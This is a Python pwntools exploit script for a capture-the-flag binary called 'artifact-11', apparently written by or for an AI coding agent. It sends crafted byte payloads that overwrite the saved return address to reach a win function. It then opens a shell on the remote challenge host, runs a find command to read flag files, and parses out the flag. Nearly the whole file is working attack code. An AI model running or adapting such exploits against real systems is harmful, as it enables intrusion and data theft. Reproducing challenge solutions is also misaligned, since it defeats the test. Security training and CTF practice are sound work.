#!/usr/bin/env python3
from __future__ import annotations

import argparse
import os
import re
import time

from pwn import context, process, remote


ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
BIN = os.path.join(ROOT, "handout", "dist-artifact-11-revenge", "artifact-11")
HOST = "challs.nusgreyhats.org"
PORT = 31267
FAKE = "grey{cr4ck3d_1t_0p3n}"

# These bytes are chosen so correct()'s output recurrence
# out[i] = input[i] ^ input[i+1] ^ (rand() % 256) ^ KEY[i]
# preserves its len/loop locals and writes saved RIP = win+8 (0x401891).
SLOT0 = b"\x89 love greycademy! <3AAAAAAAAAAQ"
SLOT1 = b'aAAAAAAAAAAAAAA\x01\x88\xc4\x84C"\xa4\x9f`AAA\x01\xc9\x07&\xa1'
SLOT2 = b"aAAAAAAAAAAAAAAAAAAAAA\x01\xeb~\xc3\x19\xbd\x1c\xe4na"


def start_io(args):
    if args.local:
        return process(BIN)
    return remote(args.host, args.port, timeout=args.timeout)


def wait_for(io, marker: bytes, timeout: float) -> bytes:
    return io.recvuntil(marker, timeout=timeout)


def fill(io, idx: int, data: bytes, timeout: float) -> None:
    wait_for(io, b"Index > ", timeout)
    io.sendline(str(idx).encode())
    wait_for(io, b">>> ", timeout)
    io.send(data + b"\n")


def corrupt_previous_terminator(io, idx: int, timeout: float) -> None:
    wait_for(io, b"Index > ", timeout)
    io.sendline(str(idx).encode())
    wait_for(io, b">>> ", timeout)
    io.send(b" \n")


def trigger(io, timeout: float) -> bytes:
    wait_for(io, b"Index > ", timeout)
    io.sendline(b"0")
    wait_for(io, b">>> ", timeout)
    io.send(b"\n")
    return wait_for(io, b"Hope you had fun! :)", timeout)


def exploit(args) -> str:
    io = start_io(args)

    fill(io, 0, SLOT0, args.timeout)
    corrupt_previous_terminator(io, 1, args.timeout)
    fill(io, 1, SLOT1, args.timeout)
    corrupt_previous_terminator(io, 2, args.timeout)
    fill(io, 2, SLOT2, args.timeout)
    pre = trigger(io, args.timeout)

    # Let /bin/sh inherit stdin after the program's final prints are flushed.
    time.sleep(float(os.environ.get("SHELL_DELAY", "0.4")))
    nonce = os.environ.get("VERIFY_NONCE", f"codex-artifact11-{int(time.time())}")
    shell_cmd = os.environ.get(
        "SHELL_CMD",
        (
            f"echo NONCE={nonce}; "
            "find / -maxdepth 3 -type f "
            "\\( -name flag -o -name flag.txt -o -name '*flag*' \\) "
            "-readable -exec sh -c 'for f; do echo FILE=$f; head -c 300 \"$f\"; echo; done' sh {} + "
            "2>/dev/null; echo SHELL_DONE; exit"
        ),
    )
    io.sendline(shell_cmd.encode())
    out = (pre + io.recvall(timeout=args.timeout)).decode("latin-1", "replace")
    print(out)

    flags = re.findall(r"grey\{[^}\n]*\}", out)
    real = [flag for flag in flags if flag != FAKE and not flag.startswith("grey{c")]
    if real:
        print(f"FLAG={real[-1]}")
    elif flags:
        print(f"ONLY_FAKE_OR_SUSPECT={flags[-1]}")
    print(f"NONCE={nonce}")
    return real[-1] if real else ""


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--local", action="store_true")
    parser.add_argument("--host", default=HOST)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument("--timeout", type=float, default=8.0)
    args = parser.parse_args()
    context.log_level = "error"
    return 0 if exploit(args) else 1


if __name__ == "__main__":
    raise SystemExit(main())
